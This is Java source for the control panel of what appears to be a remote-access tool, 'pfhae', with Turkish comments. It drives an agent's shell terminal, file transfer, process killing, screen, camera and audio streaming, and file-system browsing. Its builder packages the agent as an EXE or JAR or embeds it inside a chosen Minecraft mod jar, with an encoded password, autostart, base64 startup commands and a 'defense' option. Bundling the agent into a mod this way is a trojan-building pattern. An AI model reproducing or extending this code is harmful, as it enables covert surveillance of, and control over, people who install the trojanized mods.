                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestTerminalOpen(String id, String shell, boolean admin) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_open", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id, "shell", shell,
                "admin", admin ? "true" : "false"));
    }

    public void requestTerminalInput(String id, String data) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_input", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id, "data", data));
    }

    public void requestTerminalClose(String id) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "terminal_close", "ver", 1,
                "from", "panel", "to", toAgent(), "id", id));
    }

    public void requestAgentScan() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "agent_scan", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestAgentKill(String pids) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "agent_kill", "ver", 1,
                "from", "panel", "to", toAgent(), "pids", pids));
    }

    public void requestProcs() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "proc_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestKill(String pid) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "proc_kill", "ver", 1,
                "from", "panel", "to", toAgent(), "pid", pid));
        ui.append("Süreç sonlandırma istendi: PID " + pid);
    }

    public void requestDevices() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "device_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void deviceAction(String instance, String action) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "device_set", "ver", 1,
                "from", "panel", "to", toAgent(), "instance", instance, "action", action));
        ui.append("Aygıt eylemi istendi: " + instance + " → " + action);
    }

    public void requestCamList() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "cam_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void cameraStart(String name) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "cam_start", "ver", 1,
                "from", "panel", "to", toAgent(), "name", name));
    }

    public void cameraStop() {
        if (!connected) return;
        sendAgent(Msg.object("type", "cam_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void cameraWindow() {
        ui.openCameraWindow();
    }

    private boolean gate() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return false;
        }
        if (!control) {
            ui.append("Kontrol yok — önce agent onaylamalı.");
            return false;
        }
        return true;
    }

    // ---------- agent üret (üretilen agent seçili WS'i kullanır) ----------

    /**
     * Proje kökünü bulur:
     * 1) Tek dosya panel (exe) modunda launcher, gömülü buildkit.zip'i
     *    %LOCALAPPDATA%\pfhae-single\<hash>\buildkit altına açar; bu klasörde
     *    agent + panel olduğundan doğrudan o döner.
     * 2) Jar modunda user.dir zaten köktür; exe modunda (panel\exe\pfhae-panel)
     *    köke ulaşmak için yukarı çıkmak gerekir. Bulunamazsa user.dir döner.
     */
    private File projectRoot() {
        File bkit = new File(System.getProperty("user.dir", "."), "buildkit").getAbsoluteFile();
        if (new File(bkit, "agent").isDirectory() && new File(bkit, "panel").isDirectory()) {
            return bkit;
        }
        File dir = new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
        while (dir != null) {
            if (new File(dir, "agent").isDirectory() && new File(dir, "panel").isDirectory()) {
                return dir;
            }
            dir = dir.getParentFile();
        }
        return new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
    }

    /** Editör için proje kökü (agent/panel/shared kaynakları). */
    public File getProjectRoot() {
        return projectRoot();
    }

    public void buildAgent() {        PanelUI.BuildOptions opt = ui.promptBuild("Agent Üret", accessPass,
                new File(new File(projectRoot(), "agent"), "icons"));
        if (opt == null) {
            ui.append("Agent üretimi iptal edildi.");
            return;
        }
        if (opt.pass.isEmpty()) {
            ui.append("Şifre girilmedi — agent üretilmedi.");
            return;
        }
        setAccessPass(opt.pass);
        ui.append("Agent derleniyor ve " + wsUrl + " + şifre ile yapılandırılıyor (çıktı: " + opt.kind.label + ")...");
        String cfg = (opt.startB64 == null || opt.startB64.isEmpty())
                ? Msg.object("ws", wsUrl, "pass", CryptoUtil.encode(opt.pass),
                        "start", opt.startCmd, "autostart", opt.autostart, "defense", opt.defense)
                : Msg.object("ws", wsUrl, "pass", CryptoUtil.encode(opt.pass),
                        "startb64", opt.startB64, "autostart", opt.autostart, "defense", opt.defense);
        writeAgentConfig(cfg);
        File agentDir = new File(projectRoot(), "agent");
        if (!new File(agentDir, "build.bat").exists()) {
            ui.append("Agent derleme HATA: build.bat bulunamadı (" + agentDir + ").");
            ui.append("Agent üretimi için panel kaynak klasörden (jar modu) çalışmalı.");
            return;
        }
        var opts = opt;
        // 1) build.bat: dist\agent.jar üretir.
        // 2) JAR: agent.json Java ZipIO ile gömülür (jar.exe yerine — crash olmaz).
        // 3) EXE/MC: embed_config.bat çalışır (eskisi gibi).
        Runnable afterBuild = () -> {
            if (opts.kind == PanelUI.OutputKind.JAR) {
                try {
                    Path jarPath = new File(projectRoot(), "agent").toPath()
                            .resolve("dist").resolve("agent.jar");
                    Path jsonPath = new File(projectRoot(), "agent").toPath()
                            .resolve("dist").resolve("agent.json");
                    if (Files.exists(jarPath) && Files.exists(jsonPath)) {
                        byte[] jsonBytes = Files.readAllBytes(jsonPath);
                        embedFileInJar(jarPath, "agent.json", jsonBytes);
                        ui.append("[build] agent.json jar'a gömüldü (Java ZipIO): " + jarPath
                                + " (" + jsonBytes.length + " bayt)");
                    }
                } catch (Exception e) {
                    ui.append("JAR gömme hatası: " + e.getMessage());
                    logToFile("[build] JAR gömme HATASI: " + e);
                }
                shipAgent(opts.pass, opts.kind, opts.modJar, opts.destDir, cfg,
                        opts.startCmd, opts.startB64, opts.startName);
            } else {
                runAgentScript(agentDir, "embed_config.bat", () -> {
                    if (opts.kind == PanelUI.OutputKind.EXE) {
                        runAgentScript(agentDir, "pack_exe.bat", () -> shipAgent(opts.pass, opts.kind,
                                opts.modJar, opts.destDir, cfg, opts.startCmd, opts.startB64, opts.startName),
                                opts.iconFile);
                    } else {
                        shipAgent(opts.pass, opts.kind, opts.modJar, opts.destDir, cfg,
                                opts.startCmd, opts.startB64, opts.startName);
                    }
                });
            }
        };
        runAgentScript(agentDir, "build.bat", afterBuild);
    }

    /** Panel Üret: build_release -> embed_config -> (EXE ise pack_panel) -> ship. */
    public void buildPanel() {
        PanelUI.PanelBuildOptions opt = ui.promptPanelBuild("Panel Üret", wsUrl, id,
                new File(new File(projectRoot(), "agent"), "icons"));
        if (opt == null) {
            ui.append("Panel üretimi iptal edildi.");
            return;
        }
        String effWs = (opt.ws == null || opt.ws.isBlank()) ? wsUrl : opt.ws.trim();
        String effId = (opt.id == null || opt.id.isBlank()) ? id : opt.id.trim();
        String cfg = Msg.object("ws", effWs, "id", effId);
        writePanelConfig(cfg);
        File panelDir = new File(projectRoot(), "panel");
        if (!new File(panelDir, "build_release.bat").exists()) {
            ui.append("Panel üretim HATA: build_release.bat bulunamadı (" + panelDir + ").");
            ui.append("Panel üretimi için panel kaynak klasörden (jar modu) çalışmalı.");
            return;
        }
        ui.append("Panel derleniyor ve " + opt.kind.label + " olarak üretiliyor...");
        Runnable ship = () -> shipPanel(opt.kind, opt.destDir, cfg);
        Runnable afterEmbed = () -> {
            if (opt.kind == PanelUI.OutputKind.JAR) {
                try {
                    Path jarPath = new File(projectRoot(), "panel").toPath()
                            .resolve("dist").resolve("panel-release.jar");
                    Path jsonPath = new File(projectRoot(), "panel").toPath()
                            .resolve("dist").resolve("panel.json");
                    if (Files.exists(jarPath) && Files.exists(jsonPath)) {
                        byte[] jsonBytes = Files.readAllBytes(jsonPath);
                        embedFileInJar(jarPath, "panel.json", jsonBytes);
                        ui.append("[build] panel.json jar'a gömüldü (Java ZipIO): " + jarPath);
                    }
                } catch (Exception e) {
                    ui.append("Panel JAR gömme hatası: " + e.getMessage());
                    logToFile("[build] Panel JAR gömme HATASI: " + e);
                }
                ship.run();
            } else {
                ship.run();
            }
        };
        runAgentScript(panelDir, "build_release.bat", () -> runAgentScript(panelDir, "embed_config.bat", () -> {
            if (opt.kind == PanelUI.OutputKind.EXE) {
                runAgentScript(panelDir, "pack_panel.bat", ship, opt.iconFile);
            } else {
                afterEmbed.run();
            }
        }));
    }

    private void writePanelConfig(String cfg) {
        File root = projectRoot();
        try {
            Path distCfg = new File(root, "panel").toPath().resolve("dist").resolve("panel.json");
            Files.createDirectories(distCfg.getParent());
            Files.writeString(distCfg, cfg, StandardCharsets.UTF_8);
            ui.append("panel.json yazıldı: " + distCfg.toAbsolutePath());
        } catch (Exception e) {
            ui.append("panel.json yazılamadı (dist): " + e.getMessage());
        }
    }

    /** Üretilen paneli manifest ile hedef dizine kopyalar (veya dist altında bırakır). */
    private void shipPanel(PanelUI.OutputKind kind, String destDir, String cfgJson) {
        File root = projectRoot();
        try {
            Path singleDir = new File(root, "panel").toPath().resolve("dist" + File.separator + "single");
            Path exe = singleDir.resolve("pfhae-panel.exe");
            Path jar = new File(root, "panel").toPath().resolve("dist" + File.separator + "panel-release.jar");
            Map<String, Object> manifest = new LinkedHashMap<>();
            manifest.put("app", "pfhae-panel");
            manifest.put("built", java.time.Instant.now().toString());
            manifest.put("ws", Msg.get(Msg.parse(cfgJson), "ws", wsUrl));
            String product = "pfhae-panel";
            String mt = renderManifest(product, manifest);
            if (kind == PanelUI.OutputKind.EXE) {
                if (!Files.exists(exe)) {
                    ui.append("[güvenlik] tek dosya panel exe bulunamadı: " + exe);
                    return;
                }
                byte[] b = Files.readAllBytes(exe);
                manifest.put("exe_size", b.length);
                manifest.put("sha256_exe", ShipGuard.sha256(b));
                mt = renderManifest(product, manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(exe, Paths.get(destDir).resolve(product + ".exe"),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(product + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] tek dosya panel → " + destDir + " (manifest ile)");
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — tek dosya panel\\dist\\single altında.");
                }
            } else {
                if (!Files.exists(jar)) {
                    ui.append("[güvenlik] panel jar bulunamadı: " + jar);
                    return;
                }
                byte[] b = Files.readAllBytes(jar);
                manifest.put("size", b.length);
                manifest.put("sha256", ShipGuard.sha256(b));
                mt = renderManifest(product, manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(jar, Paths.get(destDir).resolve("pfhae-panel.jar"),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(product + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] panel jar → " + destDir);
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — panel jar panel\\dist altında.");
                }
            }
        } catch (Exception e) {
            ui.append("Panel dağıtım hatası: " + e.getMessage());
        }
    }

    /** Agent klasöründe bir .bat'i cmd /c ile çalıştırır; başarılıysa after çalışır. */
    private void runAgentScript(File agentDir, String bat, Runnable after, String... extraArgs) {
        try {
            ProcessBuilder pb = new ProcessBuilder("cmd", "/c", bat);
            for (String a : extraArgs) {
                if (a != null && !a.isEmpty()) pb.command().add(a);
            }
            pb.directory(agentDir);
            pb.redirectErrorStream(true);
            // Tek dosya (exe) modunda çalışıyorsak betiklere gömülü runtime'ı ve
            // hazır runtime.zip/buildkit.zip'i bildir: jlink'i atlar, javac/jar'ı
            // gömülü runtime'dan bulur (kaynak ağacına/kurulu JDK'ya gerek kalmaz).
            File base = new File(System.getProperty("user.dir", ".")).getAbsoluteFile();
            if (new File(new File(base, "buildkit"), "agent").isDirectory()) {
                pb.environment().put("PFHAE_JAVA", new File(base, "runtime").getAbsolutePath());
                pb.environment().put("PFHAE_RUNTIME_ZIP", new File(base, "runtime.zip").getAbsolutePath());
                pb.environment().put("PFHAE_BUILDKIT_ZIP", new File(base, "buildkit.zip").getAbsolutePath());
            }
            ui.append("[build] " + bat + " çalışıyor (" + agentDir.getAbsolutePath() + ")...");
            logToFile("[build] " + bat + " çalıştırılıyor: " + pb.command());
            logToFile("[build] PFHAE_JAVA=" + pb.environment().getOrDefault("PFHAE_JAVA", "(yok)"));
            Process p = pb.start();
            new Thread(() -> {
                StringBuilder output = new StringBuilder();
                try (var r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                    String line;
                    while ((line = r.readLine()) != null) {
                        output.append(line).append('\n');
                        ui.append("  build> " + line);
                    }
                } catch (Exception e) {
                    ui.append("  build> okuma hatası: " + e.getMessage());
                }
                try {
                    boolean finished = p.waitFor(120, TimeUnit.SECONDS);
                    if (!finished) {
                        ui.append("Derleme zaman aşımı (120sn) — process öldürülüyor (" + bat + ").");
                        p.destroyForcibly();
                    }
                    int rc = finished ? p.exitValue() : -1;
                    boolean ok = rc == 0;
                    if (ok) {
                        ui.append(bat + " tamam.");
                    } else {
                        ui.append("Derleme HATA (" + bat + ") — çıkış kodu: " + rc);
                        if (output.length() > 0) {
                            String tail = output.toString().trim();
                            if (tail.length() > 800) tail = tail.substring(tail.length() - 800);
                            ui.append("  son çıkış:\n" + tail);
                        }
                    }
                    logToFile("[build] " + bat + " sonuç: rc=" + rc + "\n" + output);
                    if (ok && after != null) after.run();
                } catch (InterruptedException e) {
                    ui.append("build kesildi.");
                }
            }).start();
        } catch (Exception e) {
            ui.append("Build başlatılamadı (" + bat + "): " + e.getMessage());
            logToFile("[build] BAŞLATMA HATASI: " + e);
        }
    }

    /** Build hatalarını dosyaya yaz: WER dialogu UI'ı bloklasa bile hata kaydı kalır. */
    private static void logToFile(String msg) {
        try {
            Path logDir = Paths.get(System.getProperty("user.home", "."), ".pfhae");
            Files.createDirectories(logDir);
            Path logFile = logDir.resolve("build.log");
            Files.writeString(logFile,
                    java.time.Instant.now() + " " + msg + "\n",
                    java.nio.file.StandardOpenOption.CREATE,
                    java.nio.file.StandardOpenOption.APPEND);
        } catch (Exception ignored) {
        }
    }

    /** Jar dosyasının içine bir dosya gömer (Java ZipIO — jar.exe/tool gerektirmez).
     *  Büyük base64'lerde bile ZIP yapısını bozmaz. */
    static void embedFileInJar(Path jarPath, String entryName, byte[] content) throws IOException {
        Path tmp = jarPath.resolveSibling(jarPath.getFileName() + ".tmp");
        try (java.util.zip.ZipInputStream zis = new java.util.zip.ZipInputStream(Files.newInputStream(jarPath));
             java.util.zip.ZipOutputStream zos = new java.util.zip.ZipOutputStream(Files.newOutputStream(tmp))) {
            java.util.zip.ZipEntry e;
            boolean found = false;
            while ((e = zis.getNextEntry()) != null) {
                zos.putNextEntry(new java.util.zip.ZipEntry(e.getName()));
                if (!e.isDirectory()) {
                    zis.transferTo(zos);
                }
                zos.closeEntry();
                found = true;
            }
            zos.putNextEntry(new java.util.zip.ZipEntry(entryName));
            zos.write(content);
            zos.closeEntry();
        }
        Files.move(tmp, jarPath, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
    }

    /**
     * Faz 4: Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır (kodlanmış hâli dışında
     *    şifre bulunmamalı — "şifre sızıntı taraması").
     * 2) SHA-256 imzaları (exe + jar) ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine agent klasörü manifest ile kopyalanır.
     */
    /**
     * Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır.
     * 2) SHA-256 imzaları (exe/jar/mc) ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine ürün kopyalanır.
     * EXE: paketli çalıştırılabilir. JAR: java -jar. MC: moda gömülü.
     */
    /**
     * Üretilen agent için Defender benzeri kontrol + dağıtım.
     * 1) Ham baytlarda düz-metin şifre sızıntısı taranır.
     * 2) SHA-256 imzaları ve build bilgisiyle manifest üretilir.
     * 3) İsteğe bağlı hedef dizine ürün kopyalanır.
     * EXE: paketli çalıştırılabilir. JAR: java -jar. MC: moda gömülü.
     */
    private void shipAgent(String pass, PanelUI.OutputKind kind, String modJarIn, String destDir,
                           String cfgJson, String startCmd, String startB64, String startB64Name) {
        File root = projectRoot();
        try {
            Path singleDir = new File(root, "agent").toPath().resolve("dist" + File.separator + "single");
            Path exe = singleDir.resolve("pfhae-agent.exe");
            Path jar = new File(root, "agent").toPath().resolve("dist" + File.separator + "agent.jar");
            String productName = "pfhae-agent";

            if (kind == PanelUI.OutputKind.MC) {
                if (modJarIn == null || modJarIn.isBlank()) {
                    ui.append("[güvenlik] mod jar seçilmedi — iptal.");
                    return;
                }
                Path modJp = Paths.get(modJarIn);
                McModEmbed.ModInfo info = McModEmbed.readInfo(modJp);
                String idOk = (info.id == null || info.id.isBlank() || "?".equals(info.id)) ? "mod" : info.id;
                String ver = (info.version == null || info.version.isBlank() || "?".equals(info.version)) ? "x"
                        : info.version;
                String mcCfg = "{\"enabled\":true,\"ws\":\"" + wsUrl + "\",\"pass\":\""
                        + CryptoUtil.encode(pass) + "\",\"id\":\"" + idOk + "-agent\""
                        + (startCmd == null || startCmd.isEmpty()
                            ? ""
                            : ",\"start\":\"" + escapeJson(startCmd) + "\"")
                        + (startB64 == null || startB64.isEmpty()
                            ? ""
                            : ",\"startb64\":\"" + escapeJson(startB64) + "\"")
                        + ",\"autostart\":\"" + escapeJson(Msg.get(Msg.parse(cfgJson), "autostart", "none"))
                        + "\"}";
                productName = idOk + "-agent";
                Path out = new File(root, "agent").toPath().resolve("dist").resolve(productName + "-" + ver + ".jar");
                McModEmbed.embed(modJp, jar, mcCfg, out);
                jar = out;
                ui.append("[mod] gömme tamam: " + out.getFileName()
                        + " (" + info.minecraft + " | " + McModEmbed.javaSuggestion(info.minecraft) + ")");
            }

            Map<String, Object> manifest = new LinkedHashMap<>();
            manifest.put("app", "pfhae-agent");
            manifest.put("built", java.time.Instant.now().toString());
            manifest.put("ws", wsUrl);

            if (kind != PanelUI.OutputKind.EXE) {
                if (!Files.exists(jar)) {
                    ui.append("[güvenlik] jar bulunamadı: " + jar);
                    return;
                }
                byte[] jb = Files.readAllBytes(jar);
                String scan = ShipGuard.scanPlaintext(pass, jb);
                manifest.put("secret_scan", scan);
                manifest.put("size", jb.length);
                String sha = ShipGuard.sha256(jb);
                manifest.put("sha256", sha);
                ui.append("[güvenlik] sızıntı taraması: " + scan);
                ui.append("[imza] sha256=" + sha);
                String mt = renderManifest("pfhae-agent", manifest);
                if (destDir != null && !destDir.isEmpty()) {
                    Files.createDirectories(Paths.get(destDir));
                    Files.copy(jar, Paths.get(destDir).resolve(jar.getFileName()),
                            StandardCopyOption.REPLACE_EXISTING);
                    Files.writeString(Paths.get(destDir).resolve(productName + ".manifest.txt"), mt,
                            StandardCharsets.UTF_8);
                    ui.append("[dağıtım] " + productName + " → " + destDir);
                } else {
                    ui.append("[dağıtım] hedef dizin verilmedi — ürün agent\\dist altında (" + jar.getFileName() + ").");
                }
                return;
            }

            // EXE: tek dosya (config jar'a gömülü; runtime exe içinde; jlink+launcher)
            if (!Files.exists(exe)) {
                ui.append("[güvenlik] tek dosya exe bulunamadı: " + exe);
                return;
            }
            byte[] exeBytes = Files.readAllBytes(exe);
            String scanE = ShipGuard.scanPlaintext(pass, exeBytes);
            manifest.put("secret_scan", scanE);
            manifest.put("exe_size", exeBytes.length);
            if (Files.exists(jar)) {
                manifest.put("jar_size", Files.size(jar));
                manifest.put("sha256_jar", ShipGuard.sha256(Files.readAllBytes(jar)));
            }
            String exeSha = ShipGuard.sha256(exeBytes);
            manifest.put("sha256_exe", exeSha);
            Path manifestFile = new File(root, "scripts").toPath().resolve("builds").resolve("pfhae-agent.manifest.txt");
            Files.createDirectories(manifestFile.getParent());
            Files.writeString(manifestFile, renderManifest("pfhae-agent", manifest), StandardCharsets.UTF_8);
            ui.append("[güvenlik] sızıntı taraması: " + scanE);
            ui.append("[imza] sha256(exe)=" + exeSha);
            ui.append("[imza] manifest: " + manifestFile.toAbsolutePath());
            if (destDir != null && !destDir.isEmpty()) {
                Files.createDirectories(Paths.get(destDir));
                Files.copy(exe, Paths.get(destDir).resolve("pfhae-agent.exe"),
                        StandardCopyOption.REPLACE_EXISTING);
                Files.writeString(Paths.get(destDir).resolve("pfhae-agent.manifest.txt"),
                        renderManifest("pfhae-agent", manifest), StandardCharsets.UTF_8);
                ui.append("[dağıtım] tek dosya agent → " + destDir + " (manifest ile)");
            } else {
                ui.append("[dağıtım] hedef dizin verilmedi — tek dosya agent\\dist\\single altında.");
            }
        } catch (Exception e) {
            ui.append("Dağıtım/güvenlik adımı hatası: " + e.getMessage());
        }
    }

    private String renderManifest(String app, Map<String, Object> m) {
        StringBuilder b = new StringBuilder(app + " manifest\n");
        for (Map.Entry<String, Object> e : m.entrySet()) {
            b.append(e.getKey()).append('=').append(e.getValue()).append('\n');
        }
        return b.toString();
    }

    private void writeAgentConfig(String cfg) {
        File root = projectRoot();
        try {
            Path distCfg = new File(root, "agent").toPath().resolve("dist").resolve("agent.json");
            Files.createDirectories(distCfg.getParent());
            Files.writeString(distCfg, cfg, StandardCharsets.UTF_8);
            ui.append("agent.json yazıldı: " + distCfg.toAbsolutePath());
        } catch (Exception e) {
            ui.append("agent.json yazılamadı (dist): " + e.getMessage());
        }
        try {
            Path appCfg = new File(root, "agent" + File.separator + "exe"
                    + File.separator + "pfhae-agent"
                    + File.separator + "app").toPath().resolve("agent.json");
            if (Files.exists(appCfg.getParent())) {
                Files.writeString(appCfg, cfg, StandardCharsets.UTF_8);
                ui.append("agent.json yazıldı: " + appCfg.toAbsolutePath());
            }
        } catch (Exception ignored) {
        }
    }

    // ---------- WS listener ----------

    private final StringBuilder textBuf = new StringBuilder();

    private final class Listener implements WebSocket.Listener {
        @Override
        public void onOpen(WebSocket webSocket) {
            lastRxMs = System.currentTimeMillis();
            webSocket.sendText(Msg.object(
                    "type", "handshake", "ver", 1,
                    "from", "panel", "role", "panel", "id", id,
                    "token", token, "group", System.getProperty("pfhae.group", "default")), true);
            WebSocket.Listener.super.onOpen(webSocket);
        }

        @Override
        public CompletionStage<?> onText(WebSocket webSocket, CharSequence data, boolean last) {
            lastRxMs = System.currentTimeMillis();
            // Büyük mesajlar (ör. şifreli canlı kare) ağ katmanında parçalanabilir;
            // parçaları birleştirip YALNIZCA son parçada işle, yoksa JSON kırılır.
            textBuf.append(data);
            if (last) {
                dispatch(textBuf.toString());
                textBuf.setLength(0);
            }
            return WebSocket.Listener.super.onText(webSocket, data, last);
        }

        @Override
        public CompletionStage<?> onPing(WebSocket webSocket, java.nio.ByteBuffer message) {
            lastRxMs = System.currentTimeMillis();
            return WebSocket.Listener.super.onPing(webSocket, message);
        }

        @Override
        public void onError(WebSocket webSocket, Throwable error) {
            if (wsRef.get() != null || connected) {
                ui.append("Bağlantı hatası: " + error.getMessage());
                scheduleReconnect();
            }
            WebSocket.Listener.super.onError(webSocket, error);
        }

        @Override
        public CompletionStage<?> onClose(WebSocket webSocket, int statusCode, String reason) {
            connected = false;
            control = false;
            e2eActive = false;
            e2eKey = null;
            targetAdmin = false;
            wsRef.set(null);
            wsOpenedAt = 0;
            lastRxMs = 0;
            autoReapproveTried = false;
            ui.setConnectionState(false);
            ui.append("Bağlantı kapandı.");
            scheduleReconnect();
            return WebSocket.Listener.super.onClose(webSocket, statusCode, reason);
        }
    }

    private void dispatch(String text) {
        Map<String, String> m = Msg.parse(text);
        String type = Msg.get(m, "type", "");
        if ("e_app".equals(type)) {
            if (e2eKey == null) {
                ui.append("E2E anahtarı yok — agent şifreli paket gönderdi. Önce 'onay' ile E2E el sıkışmasını tamamlayın.");
                return;
            }
            String inner = E2E.decrypt(e2eKey, Msg.get(m, "data", ""));
            if (inner == null) { ui.append("E2E çözümleme başarısız — paket atlandı."); return; }
            dispatch(inner);
            return;
        }
        switch (type) {
            case "handshake_ok" -> {
                connected = true;
                ui.setConnectionState(true);
                ui.append("Panel bağlı ve hazır.");
                maybeAutoReapprove();
            }
            case "handshake_denied" -> ui.append("TOKEN HATALI — bağlantı reddedildi.");
            case "keepalive" -> {
            }
            case "error" -> ui.append("[sunucu] " + Msg.get(m, "message", "?"));
            case "notify" -> ui.append("[notify] " + Msg.get(m, "message", ""));
            case "agent_list" -> handleAgentList(text);
            case "server_stat" -> ui.updateServer(m);
            case "server_log" -> ui.updateServerLog(Msg.get(m, "lines", ""));
            case "e_hello_r" -> handleE2eHelloR(m);
            case "e_auth_ok" -> onE2eAuthOk(m);
            case "approval_response" -> {
                boolean ok = "true".equals(Msg.get(m, "approved", "false"));
                control = ok;
                ui.append(ok ? "Agent ONAYLADI — kontrol devri aktif."
                        : "Agent REDDETTİ — yetki açılmadı.");
            }
            case "cmd_result" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                ui.append("--- komut sonucu (" + (ok ? "başarılı" : "hata") + ") ---");
                String out = Msg.get(m, "output", "");
                ui.append(out);
                ui.appendTerminal(out);
            }
            case "file_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (ok) {
                    String path = Msg.get(m, "path", "");
                    ui.append("Dosya agent'a ulaştı: " + Msg.get(m, "name", "?")
                            + " (" + Msg.get(m, "size", "?") + " bayt)"
                            + (path.isEmpty() ? "" : " -> " + path));
                } else {
                    ui.append("Dosya HATASI: " + Msg.get(m, "error", "?"));
                }
            }
            case "file_data" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    pendingDownload = null;
                    ui.append("Dosya alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                String name = sanitize(Msg.get(m, "name", "file.bin"));
                String b64 = Msg.get(m, "data", "");
                try {
                    byte[] data = Base64.getDecoder().decode(b64);
                    Path target = (pendingDownload != null) ? pendingDownload
                            : downloads.resolve(name);
                    Files.write(target, data);
                    ui.append("Dosya kaydedildi: " + target.toAbsolutePath()
                            + " (" + data.length + " bayt)");
                } catch (Exception e) {
                    ui.append("Dosya kaydedilemedi: " + e.getMessage());
                } finally {
                    pendingDownload = null;
                }
            }
            case "screen_data" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                if (!ok) {
                    ui.append("Ekran alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                int sw = parseInt(Msg.get(m, "sw", "0"), 0);
                int sh = parseInt(Msg.get(m, "sh", "0"), 0);
                int mx = parseInt(Msg.get(m, "mx", "-1"), -1);
                int my = parseInt(Msg.get(m, "my", "-1"), -1);
                boolean blank = "true".equals(Msg.get(m, "blank", "false"));
                boolean headless = "true".equals(Msg.get(m, "headless", "false"));
                ui.showScreen(Msg.get(m, "data", ""), sw, sh, blank, headless, mx, my);
            }
            case "screen_stream" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) return;
                int sw = parseInt(Msg.get(m, "sw", "0"), 0);
                int sh = parseInt(Msg.get(m, "sh", "0"), 0);
                int mx = parseInt(Msg.get(m, "mx", "-1"), -1);
                int my = parseInt(Msg.get(m, "my", "-1"), -1);
                boolean blank = "true".equals(Msg.get(m, "blank", "false"));
                boolean headless = "true".equals(Msg.get(m, "headless", "false"));
                String data = Msg.get(m, "data", "");
                ui.showLiveFrame(data, sw, sh, blank, headless, mx, my);
                ui.showScreen(data, sw, sh, blank, headless, mx, my);
            }
            case "input_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String action = Msg.get(m, "action", "?");
                String detail = Msg.get(m, "detail", Msg.get(m, "error", ""));
                ui.append("[giriş:" + action + "] " + (ok ? detail : "HATA: " + detail));
            }
            case "monitor_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Monitör listesi alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                String raw = Msg.get(m, "monitors", "");
                java.util.List<String> names = new java.util.ArrayList<>();
                for (String e : raw.split(";")) {
                    if (!e.isEmpty()) names.add(e);
                }
                String current = Msg.get(m, "current", "0");
                ui.updateMonitors(names, current);
            }
            case "monitor_set_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Monitör değiştirilemedi: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.setMonitorSelected(Msg.get(m, "monitor", "0"));
            }
            case "audio_ack" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String state = Msg.get(m, "state", "?");
                ui.setAudioState(ok && "on".equals(state));
            }
            case "live_adjust_ack" -> {
                if ("true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Canlı ayar güncellendi: " + Msg.get(m, "fps", "?") + "fps,"
                            + " kalite=" + Msg.get(m, "quality", "?"));
                }
            }
            case "audio_data" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) return;
                byte[] pcm = Base64.getDecoder().decode(Msg.get(m, "data", ""));
                ui.feedAudio(pcm);
            }
            case "fs_list_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Dosya sistemi hatası: " + Msg.get(m, "error", "?"));
                    ui.showFsError(Msg.get(m, "error", "?"));
                    return;
                }
                ui.showFs(Msg.get(m, "path", ""), Msg.get(m, "parent", ""), Msg.get(m, "entries", ""));
            }
            case "fs_places_r" -> {
                if (!"true".equals(Msg.get(m, "ok", "false"))) {
                    ui.append("Hızlı yerler alınamadı: " + Msg.get(m, "error", "?"));
                    return;
                }
                ui.showFsPlaces(Msg.get(m, "places", ""));
            }
            case "fs_op_r" -> {
                boolean ok = "true".equals(Msg.get(m, "ok", "false"));
                String path = Msg.get(m, "path", "");
                if (ok) {
                    ui.append("İşlem başarılı: " + path);
                    ui.refreshFsBrowser();
                } else {
